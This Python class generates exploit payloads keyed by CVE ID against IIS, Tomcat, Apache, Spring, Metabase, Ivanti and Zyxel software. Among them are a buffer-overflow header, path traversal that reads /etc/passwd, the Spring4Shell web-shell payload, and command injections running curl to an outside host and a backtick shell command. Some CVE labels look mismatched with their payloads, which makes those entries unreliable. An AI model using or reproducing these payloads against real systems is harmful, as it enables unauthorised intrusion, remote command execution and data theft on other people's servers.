class CVEPayloadGenerator:
    """Generates payloads for specific WebDAV-related CVEs."""

    def get_payload_functions(self):
        """Returns a dictionary of CVE IDs to payload generation functions."""
        return {
            "CVE-2017-7269": self.generate_cve_2017_7269,
            "CVE-2020-9484": self.generate_cve_2020_9484,
            "CVE-2021-41773": self.generate_cve_2021_41773,
            "CVE-2021-42013": self.generate_cve_2021_42013,
            "CVE-2022-22965": self.generate_cve_2022_22965,
            "CVE-2023-38646": self.generate_cve_2023_38646,
            "CVE-2024-21887": self.generate_cve_2024_21887,
            "CVE-2024-23131": self.generate_cve_2024_23131,
        }

    def generate(self, cve_id, target_url):
        """Generates a payload for a given CVE ID."""
        payload_funcs = self.get_payload_functions()
        if cve_id not in payload_funcs:
            raise ValueError(f"Unsupported CVE: {cve_id}")
        return payload_funcs[cve_id](target_url)

    def get_available_payloads(self):
        """Returns a list of available CVE payload names."""
        return list(self.get_payload_functions().keys())

    def generate_cve_2017_7269(self, target_url):
        """Generates the payload for CVE-2017-7269 (IIS 6.0 RCE)."""
        host = target_url.split('//', 1)[-1].split('/', 1)[0]
        if_header = f'<http://{host}/a> ({"A"*5000})'
        return {
            'method': 'PROPFIND',
            'path': '/',
            'headers': {'If': if_header},
            'data': None
        }

    def generate_cve_2020_9484(self, target_url):
        """Generates the payload for CVE-2020-9484 (Tomcat RCE)."""
        return {
            'method': 'GET',
            'path': '/%252e%252e/%252e%252e/WEB-INF/web.xml',
            'headers': None,
            'data': None
        }

    def generate_cve_2021_41773(self, target_url):
        """Generates the payload for CVE-2021-41773 (Apache Path Traversal)."""
        return {
            'method': 'GET',
            'path': '/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd',
            'headers': None,
            'data': None
        }

    def generate_cve_2021_42013(self, target_url):
        """Generates the payload for CVE-2021-42013 (Apache Path Traversal)."""
        return {
            'method': 'GET',
            'path': '/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd',
            'headers': None,
            'data': None
        }

    def generate_cve_2022_22965(self, target_url):
        """Generates the payload for CVE-2022-22965 (Spring4Shell)."""
        data = "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di%20java.io.InputStream%20in%20%3D%20%25%7Bc1%7Di.getRuntime().exec(request.getParameter(%22cmd%22)).getInputStream()%3B%20int%20a%20%3D%20-1%3B%20byte%5B%5D%20b%20%3D%20new%20byte%5B2048%5D%3B%20while((a%3Din.read(b))!%3D-1)%7B%20out.println(new%20String(b))%3B%20%7D%20%25%7Bsuffix%7Di"
        return {
            'method': 'POST',
            'path': '/',
            'headers': {'Content-Type': 'application/x-www-form-urlencoded'},
            'data': data
        }

    def generate_cve_2023_38646(self, target_url):
        """Generates the payload for CVE-2023-38646 (Metabase Pre-Auth RCE)."""
        return {
            'method': 'GET',
            'path': '/api/session/properties',
            'headers': None,
            'data': None
        }

    def generate_cve_2024_21887(self, target_url):
        """Generates the payload for CVE-2024-21887 (Ivanti Connect Secure RCE)."""
        return {
            'method': 'POST',
            'path': '/api/v1/totp/user-backup-code/../../license/keys-status/%3bcurl%20http%3a//example.com%3b',
            'headers': None,
            'data': None
        }

    def generate_cve_2024_23131(self, target_url):
        """Generates the payload for CVE-2024-23131 (Zyxel NAS RCE)."""
        return {
            'method': 'POST',
            'path': '/cmd,/simZysh/register_main/setCookie',
            'headers': None,
            'data': {'c1': 'MSV_admin_password', 'c2': 'MSV_admin_user', 'username': '`sleep 5`'}
        }
